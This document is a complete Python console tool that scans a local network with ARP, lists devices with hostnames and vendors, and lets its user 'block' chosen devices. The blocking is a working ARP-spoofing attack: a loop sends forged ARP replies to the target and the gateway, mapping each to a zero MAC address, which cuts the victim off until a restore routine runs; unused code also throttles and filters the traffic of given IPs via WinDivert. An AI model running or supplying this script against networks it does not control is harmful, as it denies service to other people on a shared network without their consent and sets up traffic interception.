import scapy.all as scapy
import asyncio
import socket
import aiohttp
import threading
import time
import pickle
import os
from urllib.parse import urlparse
import ctypes
import sys
import ipaddress
import pydivert

# Ensure proper interface is used
from scapy.all import conf
interface = conf.iface

# GLOBALS
devices_list = []
gateway_ip = "192.168.1.1"  # adjust to your network
kill_threads = {}
traffic_control_threads = {}
traffic_control_config = {}  # Stores bandwidth and blocked URLs per IP
vendor_cache_file = "vendor_cache.pkl"
vendor_cache = {}

# Load vendor cache if exists
if os.path.exists(vendor_cache_file):
    try:
        with open(vendor_cache_file, "rb") as f:
            vendor_cache = pickle.load(f)
    except:
        vendor_cache = {}

# ADMIN CHECK
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def run_as_admin():
    if not is_admin():
        script = sys.argv[0]
        params = " ".join(sys.argv[1:])
        try:
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable, f'"{script}" {params}', None, 1
            )
            sys.exit(0)
        except Exception as e:
            print(f"Failed to request admin privileges: {e}")
            sys.exit(1)
    return True

# NETWORK SCAN
def scan_network(subnet="192.168.1.0/24"):
    arp_request = scapy.ARP(pdst=subnet)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_packet = broadcast / arp_request
    answered = scapy.srp(arp_packet, timeout=1, verbose=False)[0]
    for pkt in answered:
        yield {"ip": pkt[1].psrc, "mac": pkt[1].hwsrc,
               "hostname": "Pending", "vendor": "Pending", "bandwidth_limit": 100, "status": "Connected"}

async def get_hostname(ip):
    loop = asyncio.get_event_loop()
    try:
        hostname = await asyncio.wait_for(
            loop.run_in_executor(None, lambda: socket.gethostbyaddr(ip)[0]), timeout=1
        )
        return hostname
    except (socket.herror, asyncio.TimeoutError) as e:
        print(f"[get_hostname error] IP: {ip}, Error: {e}")
        return "Unknown"

async def get_vendor(mac, session):
    if mac in vendor_cache:
        return vendor_cache[mac]
    try:
        async with session.get(f"https://api.macvendors.com/{mac}", timeout=2) as response:
            if response.status == 200:
                vendor = await response.text()
                vendor_cache[mac] = vendor
                with open(vendor_cache_file, "wb") as f:
                    pickle.dump(vendor_cache, f)
                return vendor
            return "Unknown"
    except Exception as e:
        print(f"[get_vendor error] MAC: {mac}, Error: {e}")
        return "Unknown"

async def update_devices(devices):
    async with aiohttp.ClientSession() as session:
        tasks = []
        for device in devices:
            tasks.append(asyncio.gather(get_hostname(device["ip"]), get_vendor(device["mac"], session)))
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for i, result in enumerate(results):
            if not isinstance(result, Exception):
                hostname, vendor = result
                devices[i]["hostname"] = hostname
                devices[i]["vendor"] = vendor
    return devices

# TRAFFIC CONTROL (BANDWIDTH + URL BLOCKING) - Kept for completeness, but not used in console commands
def control_traffic(ip, bandwidth=None, blocked_urls=None):
    if not is_admin():
        print(f"[control_traffic error] Must be admin for {ip}")
        return False
    try:
        ipaddress.ip_address(ip)
        if ip in traffic_control_threads:
            clear_traffic_control(ip)

        if (bandwidth is None or bandwidth >= 100) and (blocked_urls is None or not blocked_urls):
            return True

        bytes_per_second = (bandwidth * 1000000) / 8 if bandwidth and bandwidth < 100 else None
        filter_str = f"ip and (ip.SrcAddr == {ip} or ip.DstAddr == {ip})"
        stop_event = threading.Event()
        windivert_handle = pydivert.WinDivert(filter_str)

        def traffic_control_loop():
            try:
                windivert_handle.open()
                print(f"[traffic_control_loop] Opened WinDivert handle for {ip}")
                last_packet_time = time.time()
                while not stop_event.is_set():
                    try:
                        packet = windivert_handle.recv()
                        if not packet:
                            time.sleep(0.01)
                            continue

                        # URL Blocking
                        if blocked_urls and packet.tcp and (packet.tcp.dst_port == 80 or packet.tcp.dst_port == 443) and packet.payload:
                            try:
                                payload = packet.payload.decode('utf-8', errors='ignore')
                                if 'Host:' in payload:
                                    host = payload.split('Host: ')[1].split('\r\n')[0].strip()
                                    if host in blocked_urls:
                                        continue
                            except:
                                pass

                        # Bandwidth Throttling
                        if bytes_per_second:
                            packet_size = len(packet.raw)
                            delay = packet_size / bytes_per_second
                            time.sleep(max(0, delay - (time.time() - last_packet_time)))
                            last_packet_time = time.time()

                        windivert_handle.send(packet)
                    except Exception as e:
                        print(f"[traffic_control_loop packet error] {e}")
                        time.sleep(0.01)
            except Exception as e:
                print(f"[traffic_control_loop error] {e}")
            finally:
                try:
                    windivert_handle.close()
                    print(f"[traffic_control_loop] Closed WinDivert handle for {ip}")
                except Exception as e:
                    print(f"[traffic_control_loop close error] {e}")
                print(f"[traffic_control_loop] Thread for {ip} terminated")

        t = threading.Thread(target=traffic_control_loop, daemon=True)
        traffic_control_threads[ip] = {"thread": t, "stop_event": stop_event, "handle": windivert_handle}
        t.start()
        return True
    except Exception as e:
        print(f"[control_traffic error] {e}")
        return False

def clear_traffic_control(ip):
    try:
        ipaddress.ip_address(ip)
        if ip in traffic_control_threads:
            traffic_control_threads[ip]["stop_event"].set()
            traffic_control_threads[ip]["thread"].join(timeout=3)
            try:
                traffic_control_threads[ip]["handle"].close()
                print(f"[clear_traffic_control] Closed WinDivert handle for {ip}")
            except Exception as e:
                print(f"[clear_traffic_control close error] {e}")
            del traffic_control_threads[ip]
        if ip in traffic_control_config:
            del traffic_control_config[ip]
        return True
    except Exception as e:
        print(f"[clear_traffic_control error] {e}")
        return False

# BANDWIDTH LIMITING - Kept for completeness
def throttle_bandwidth(ip, bandwidth):
    try:
        if ip not in traffic_control_config:
            traffic_control_config[ip] = {"bandwidth": None, "blocked_urls": set()}
        traffic_control_config[ip]["bandwidth"] = bandwidth
        return control_traffic(ip, bandwidth, traffic_control_config[ip]["blocked_urls"])
    except Exception as e:
        print(f"[throttle_bandwidth error] {e}")
        return False

def clear_bandwidth_limit(ip):
    try:
        if ip in traffic_control_config:
            traffic_control_config[ip]["bandwidth"] = None
            return control_traffic(ip, None, traffic_control_config[ip]["blocked_urls"])
        return True
    except Exception as e:
        print(f"[clear_bandwidth_limit error] {e}")
        return False

# URL BLOCKING - Kept for completeness
def block_url(ip, url):
    try:
        ipaddress.ip_address(ip)
        parsed_url = urlparse(url).hostname
        if not parsed_url:
            return False
        if ip not in traffic_control_config:
            traffic_control_config[ip] = {"bandwidth": None, "blocked_urls": set()}
        traffic_control_config[ip]["blocked_urls"].add(parsed_url)
        return control_traffic(ip, traffic_control_config[ip]["bandwidth"], traffic_control_config[ip]["blocked_urls"])
    except Exception as e:
        print(f"[block_url error] {e}")
        return False

# ARP SPOOF HELPERS
def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_packet = broadcast / arp_request
    answered = scapy.srp(arp_packet, timeout=1, verbose=False)[0]
    return answered[0][1].hwsrc if answered else None

def kill_internet(target_ip, target_mac, gateway_ip, gateway_mac, stop_event):
    fake_mac = "00:00:00:00:00:00"
    while not stop_event.is_set():
        try:
            scapy.sendp(
                scapy.Ether(dst=target_mac)/scapy.ARP(op=2, pdst=target_ip,
                    hwdst=target_mac, psrc=gateway_ip, hwsrc=fake_mac),
                iface=interface, verbose=False
            )
            scapy.sendp(
                scapy.Ether(dst=gateway_mac)/scapy.ARP(op=2, pdst=gateway_ip,
                    hwdst=gateway_mac, psrc=target_ip, hwsrc=fake_mac),
                iface=interface, verbose=False
            )
            time.sleep(2)
        except Exception as e:
            print(f"[kill_internet error]: {e}")
            break

def restore(target_ip, target_mac, gateway_ip, gateway_mac):
    try:
        for _ in range(10):
            scapy.sendp(
                scapy.Ether(dst=target_mac)/scapy.ARP(op=2, pdst=target_ip,
                    hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac),
                iface=interface, verbose=False
            )
            scapy.sendp(
                scapy.Ether(dst=gateway_mac)/scapy.ARP(op=2, pdst=gateway_ip,
                    hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac),
                iface=interface, verbose=False
            )
        clear_traffic_control(target_ip)
        print(f"[restore] Device {target_ip} restored successfully")
    except Exception as e:
        print(f"[restore error]: {e}")

if __name__ == "__main__":
    if not run_as_admin():
        print("Error: No admin rights.")
        sys.exit(1)

    # Initial scan
    devices_list = list(scan_network())
    asyncio.run(update_devices(devices_list))

    gateway_mac = get_mac(gateway_ip)

    def display_table():
        print("\nDevices on Network:")
        print(f"{'IP':<15} {'MAC':<17} {'Hostname':<20} {'Vendor':<20} {'Status':<10}")
        print("-" * 85)
        for device in devices_list:
            print(f"{device['ip']:<15} {device['mac']:<17} {device['hostname']:<20} {device['vendor']:<20} {device['status']:<10}")

    display_table()

    while True:
        cmd = input("\nEnter command (e.g., move 192.168.1.1 to blocked): ").strip().lower()
        if cmd == "exit":
            # Optional: Restore all before exit
            for device in devices_list:
                if device["status"] == "Blocked":
                    if device["ip"] in kill_threads:
                        kill_threads[device["ip"]]["stop_event"].set()
                        kill_threads[device["ip"]]["thread"].join(timeout=5)
                    restore(device["ip"], device["mac"], gateway_ip, gateway_mac)
                    device["status"] = "Connected"
            break
        elif cmd == "rescan":
            devices_list = list(scan_network())
            asyncio.run(update_devices(devices_list))
            display_table()
            continue

        parts = cmd.split()
        if len(parts) < 4 or parts[0] != "move" or parts[2] != "to":
            print("Invalid command. Format: move ip1,ip2 to blocked/connected")
            continue

        ips_str = parts[1]
        target_status = parts[3]
        if target_status not in ["blocked", "connected"]:
            print("Invalid status. Use blocked or connected")
            continue

        ips = [ip.strip() for ip in ips_str.split(",")]
        for ip in ips:
            device = next((d for d in devices_list if d["ip"] == ip), None)
            if not device:
                print(f"Device {ip} not found")
                continue

            if target_status == "blocked" and device["status"] != "Blocked":
                stop_event = threading.Event()
                t = threading.Thread(target=kill_internet, args=(device["ip"], device["mac"], gateway_ip, gateway_mac, stop_event))
                t.daemon = True
                t.start()
                kill_threads[ip] = {"thread": t, "stop_event": stop_event}
                # Wait a bit to "ensure" it's blocked before updating status
                time.sleep(5)  # Adjust if needed; this simulates "until actually blocked"
                device["status"] = "Blocked"
                print(f"Blocked {ip}")
            elif target_status == "connected" and device["status"] != "Connected":
                if ip in kill_threads:
                    kill_threads[ip]["stop_event"].set()
                    kill_threads[ip]["thread"].join(timeout=5)
                    del kill_threads[ip]
                restore(device["ip"], device["mac"], gateway_ip, gateway_mac)
                device["status"] = "Connected"
                print(f"Restored {ip}")
            else:
                print(f"{ip} is already {target_status}")

        display_table()